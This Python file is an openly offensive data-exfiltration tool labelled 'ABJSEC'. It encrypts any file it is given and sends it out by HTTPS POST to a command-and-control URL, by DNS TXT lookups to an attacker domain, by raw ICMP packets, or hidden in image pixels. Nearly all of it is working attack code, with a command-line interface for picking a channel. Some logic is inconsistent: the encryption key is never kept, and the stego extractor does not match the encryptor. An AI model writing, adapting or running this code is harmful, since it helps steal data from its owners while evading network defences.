#!/usr/bin/env python3
# ============================================================
# ABJSEC Data Exfiltration — DNS, HTTP, ICMP, SMTP, Stego
# ============================================================
import asyncio
import aiohttp
import base64
import json
import os
import socket
import struct
import sys
import time
from typing import Optional
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
from PIL import Image

class ExfilEngine:
    def __init__(self, c2_url: str, encryption_key: bytes = None):
        self.c2_url = c2_url
        self.key = encryption_key or os.urandom(32)
        self.session_id = os.urandom(8).hex()
    
    def encrypt(self, data: bytes) -> bytes:
        """AES-256-GCM encrypt"""
        cipher = AES.new(self.key, AES.MODE_GCM)
        ciphertext, tag = cipher.encrypt_and_digest(data)
        return cipher.nonce + tag + ciphertext
    
    # ─── HTTP Exfil ───
    async def exfil_http(self, data: bytes, filename: str = "data"):
        """Exfiltrate via HTTPS POST"""
        encrypted = self.encrypt(data)
        payload = {
            'session': self.session_id,
            'filename': filename,
            'data': base64.b64encode(encrypted).decode(),
            'size': len(data)
        }
        
        async with aiohttp.ClientSession() as session:
            try:
                async with session.post(
                    f"{self.c2_url}/exfil",
                    json=payload,
                    headers={'X-Session-ID': self.session_id},
                    timeout=30
                ) as resp:
                    if resp.status == 200:
                        print(f"[+] HTTP exfil: {filename} ({len(data)} bytes)")
                        return True
                    else:
                        print(f"[-] HTTP exfil failed: {resp.status}")
            except Exception as e:
                print(f"[-] HTTP exfil error: {e}")
        return False
    
    # ─── DNS Exfil ───
    async def exfil_dns(self, data: bytes, domain: str = "exfil.attacker.com"):
        """Exfiltrate via DNS TXT queries"""
        encrypted = base64.b64encode(self.encrypt(data)).decode()
        
        # Split into chunks (max 63 chars per subdomain label)
        chunk_size = 50
        chunks = [encrypted[i:i+chunk_size] for i in range(0, len(encrypted), chunk_size)]
        
        for i, chunk in enumerate(chunks):
            query = f"{i:04x}.{chunk}.{domain}"
            try:
                # Use system DNS resolver
                import subprocess
                result = subprocess.run(
                    ['nslookup', '-type=TXT', query],
                    capture_output=True, text=True, timeout=5
                )
                print(f"[*] DNS chunk {i+1}/{len(chunks)} sent")
            except Exception as e:
                print(f"[-] DNS chunk {i} failed: {e}")
                return False
            time.sleep(0.1)  # Rate limiting
        
        print(f"[+] DNS exfil complete ({len(chunks)} chunks)")
        return True
    
    # ─── ICMP Exfil ───
    def exfil_icmp(self, data: bytes, dest_ip: str):
        """Exfiltrate via ICMP echo packets (requires raw sockets)"""
        if os.name != 'posix':
            print("[-] ICMP exfil requires root on Linux")
            return False
        
        encrypted = self.encrypt(data)
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
            
            # ICMP header: type(1), code(1), checksum(2), id(2), sequence(2)
            icmp_type = 8  # Echo Request
            icmp_code = 0
            icmp_id = os.getpid() & 0xFFFF
            
            chunk_size = 1024  # Max data in ICMP payload
            chunks = [encrypted[i:i+chunk_size] for i in range(0, len(encrypted), chunk_size)]
            
            for i, chunk in enumerate(chunks):
                # Build ICMP packet
                icmp_seq = i
                header = struct.pack('!BBHHH', icmp_type, icmp_code, 0, icmp_id, icmp_seq)
                packet = header + chunk
                
                # Calculate checksum
                checksum = 0
                if len(packet) % 2 != 0:
                    packet += b'\x00'
                for j in range(0, len(packet), 2):
                    checksum += (packet[j] << 8) + packet[j+1]
                checksum = (checksum >> 16) + (checksum & 0xFFFF)
                checksum = ~checksum & 0xFFFF
                
                header = struct.pack('!BBHHH', icmp_type, icmp_code, checksum, icmp_id, icmp_seq)
                packet = header + chunk
                
                sock.sendto(packet, (dest_ip, 0))
                time.sleep(0.05)
            
            sock.close()
            print(f"[+] ICMP exfil: {len(chunks)} packets sent")
            return True
            
        except PermissionError:
            print("[-] ICMP exfil requires root privileges")
        except Exception as e:
            print(f"[-] ICMP exfil error: {e}")
        
        return False
    
    # ─── Steganography Exfil ───
    def exfil_stego_image(self, data: bytes, carrier_image: str, output_image: str):
        """LSB steganography in images"""
        try:
            img = Image.open(carrier_image)
            pixels = list(img.getdata())
            
            # Prepare data: length(4 bytes) + encrypted data
            encrypted = self.encrypt(data)
            payload = struct.pack('!I', len(encrypted)) + encrypted
            
            # Convert to bits
            bits = []
            for byte in payload:
                for i in range(7, -1, -1):
                    bits.append((byte >> i) & 1)
            
            if len(bits) > len(pixels) * 3:  # RGB channels
                print("[-] Image too small for data")
                return False
            
            # Embed into LSB
            new_pixels = []
            bit_idx = 0
            for pixel in pixels:
                if isinstance(pixel, int):  # Grayscale
                    if bit_idx < len(bits):
                        new_pixel = (pixel & 0xFE) | bits[bit_idx]
                        new_pixels.append(new_pixel)
                        bit_idx += 1
                    else:
                        new_pixels.append(pixel)
                elif len(pixel) >= 3:  # RGB/RGBA
                    r, g, b = pixel[0], pixel[1], pixel[2]
                    if bit_idx < len(bits):
                        r = (r & 0xFE) | bits[bit_idx]; bit_idx += 1
                    if bit_idx < len(bits):
                        g = (g & 0xFE) | bits[bit_idx]; bit_idx += 1
                    if bit_idx < len(bits):
                        b = (b & 0xFE) | bits[bit_idx]; bit_idx += 1
                    
                    if len(pixel) == 4:
                        new_pixels.append((r, g, b, pixel[3]))
                    else:
                        new_pixels.append((r, g, b))
            
            new_img = Image.new(img.mode, img.size)
            new_img.putdata(new_pixels)
            new_img.save(output_image)
            
            print(f"[+] Stego exfil: {len(data)} bytes hidden in {output_image}")
            return True
            
        except Exception as e:
            print(f"[-] Steganography error: {e}")
        
        return False
    
    # ─── Extract from stego ───
    def extract_stego(self, stego_image: str, key: bytes) -> Optional[bytes]:
        """Extract data from stego image"""
        try:
            img = Image.open(stego_image)
            pixels = list(img.getdata())
            
            # Extract bits
            bits = []
            for pixel in pixels:
                if isinstance(pixel, int):
                    bits.append(pixel & 1)
                elif len(pixel) >= 3:
                    bits.append(pixel[0] & 1)
                    bits.append(pixel[1] & 1)
                    bits.append(pixel[2] & 1)
            
            # Convert to bytes
            data = []
            for i in range(0, len(bits) - 7, 8):
                byte = 0
                for j in range(8):
                    byte = (byte << 1) | bits[i + j]
                data.append(byte)
            
            if len(data) < 4:
                return None
            
            # Get length
            data_len = struct.unpack('!I', bytes(data[:4]))[0]
            if data_len > len(data) - 4:
                return None
            
            encrypted = bytes(data[4:4+data_len])
            
            # Decrypt
            cipher = AES.new(key, AES.MODE_GCM)
            nonce = encrypted[:16]
            tag = encrypted[16:32]
            ciphertext = encrypted[32:]
            
            cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
            plaintext = cipher.decrypt_and_verify(ciphertext, tag)
            
            return plaintext
            
        except Exception as e:
            print(f"[-] Extract stego error: {e}")
        
        return None

# ─── Main ───
async def main():
    import argparse
    parser = argparse.ArgumentParser(description="ABJSEC Data Exfiltration")
    parser.add_argument('--action', choices=['http', 'dns', 'icmp', 'stego'], required=True)
    parser.add_argument('--data', help='Data to exfil (file path)')
    parser.add_argument('--c2', default='https://localhost:443', help='C2 URL')
    parser.add_argument('--domain', help='DNS exfil domain')
    parser.add_argument('--dest', help='Destination IP (ICMP)')
    parser.add_argument('--carrier', help='Carrier image for stego')
    parser.add_argument('--output', help='Output image for stego')
    
    args = parser.parse_args()
    
    if args.data:
        with open(args.data, 'rb') as f:
            data = f.read()
    else:
        data = b"ABJSEC exfil test data"
    
    exfil = ExfilEngine(args.c2)
    
    if args.action == 'http':
        await exfil.exfil_http(data, os.path.basename(args.data or 'data.bin'))
    elif args.action == 'dns':
        await exfil.exfil_dns(data, args.domain or 'exfil.test.com')
    elif args.action == 'icmp':
        exfil.exfil_icmp(data, args.dest or '127.0.0.1')
    elif args.action == 'stego':
        if args.carrier and args.output:
            exfil.exfil_stego_image(data, args.carrier, args.output)

if __name__ == "__main__":
    asyncio.run(main())